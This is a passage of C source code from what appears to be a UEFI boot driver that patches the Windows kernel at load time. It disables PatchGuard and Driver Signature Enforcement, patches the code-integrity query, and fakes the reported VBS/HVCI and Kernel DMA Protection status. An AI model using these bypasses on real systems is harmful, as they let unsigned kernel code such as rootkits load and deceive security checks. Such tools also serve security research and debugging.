	// Patch INIT and .text sections to disable PatchGuard
	PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Disabling PatchGuard... [INIT RVA: 0x%X - 0x%X]\r\n",
		InitSection->VirtualAddress, InitSection->VirtualAddress + InitSection->SizeOfRawData);
	Status = DisablePatchGuard(ImageBase,
								NtHeaders,
								InitSection,
								TextSection,
								BuildNumber);
	if (EFI_ERROR(Status))
		return Status;

	PRINT_KERNEL_PATCH_MSG(L"\r\n[PatchNtoskrnl] Successfully disabled PatchGuard.\r\n");

	if (gDriverConfig.FakeVbs != 0 && BuildNumber >= 16299)
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Emulating VBS/HVCI state (%s)...\r\n",
			gDriverConfig.FakeVbs == 2 ? L"audit" : L"enforced");
		CONST EFI_STATUS VbsStatus = FakeVbsQuerySet(ImageBase, NtHeaders, PageSection, gDriverConfig.FakeVbs);
		if (EFI_ERROR(VbsStatus))
			PRINT_KERNEL_PATCH_MSG(L"    WARNING: VBS query validation failed (%r); no VBS query patches applied.\r\n", VbsStatus);
	}
	else if (gDriverConfig.FakeVbs != 0)
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] VBS query emulation requires Windows 10 build 16299 or newer.\r\n");

	if (gDriverConfig.FakeDma != 0)
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] Emulating Kernel DMA Protection availability...\r\n");
		CONST EFI_STATUS DmaStatus = FakeDmaProtectionAvailable(ImageBase, NtHeaders, PageSection);
		if (EFI_ERROR(DmaStatus))
			PRINT_KERNEL_PATCH_MSG(L"    WARNING: could not patch the DMA protection query: %llx (%r).\r\n", DmaStatus, DmaStatus);
	}

	if (gDriverConfig.DseBypassMethod == DSE_DISABLE_AT_BOOT ||
		(BuildNumber < 9200 && gDriverConfig.DseBypassMethod == DSE_DISABLE_SETVARIABLE_HOOK))
	{
		PRINT_KERNEL_PATCH_MSG(L"[PatchNtoskrnl] %S... [PAGE RVA: 0x%X - 0x%X]\r\n",
			gDriverConfig.DseBypassMethod == DSE_DISABLE_AT_BOOT ? L"Disabling DSE" : L"Ensuring safe DSE bypass",
			PageSection->VirtualAddress, PageSection->VirtualAddress + PageSection->SizeOfRawData);
		Status = DisableDSE(ImageBase, NtHeaders, PageSection,
			gDriverConfig.DseBypassMethod, BuildNumber);
		if (EFI_ERROR(Status))
			return Status;
		if (gDriverConfig.DseBypassMethod == DSE_DISABLE_AT_BOOT)
			PRINT_KERNEL_PATCH_MSG(L"\r\n[PatchNtoskrnl] Successfully disabled DSE.\r\n");
	}

	if (BuildNumber >= 16299 && gDriverConfig.DseBypassMethod == DSE_DISABLE_AT_BOOT && !gVbsQueryPatched)
	{
		UINT8* CiQuery = NULL;
		CONST EFI_STATUS CiStatus = FindSeCodeIntegrityQueryInformationPatch(ImageBase,
			NtHeaders, PageSection, &CiQuery);
		if (EFI_ERROR(CiStatus))
			PRINT_KERNEL_PATCH_MSG(L"    WARNING: could not patch the CI query (%r).\r\n", CiStatus);
		else
			ApplySeCodeIntegrityQueryInformationPatch(ImageBase, CiQuery, 1);
	}

	return EFI_SUCCESS;
}
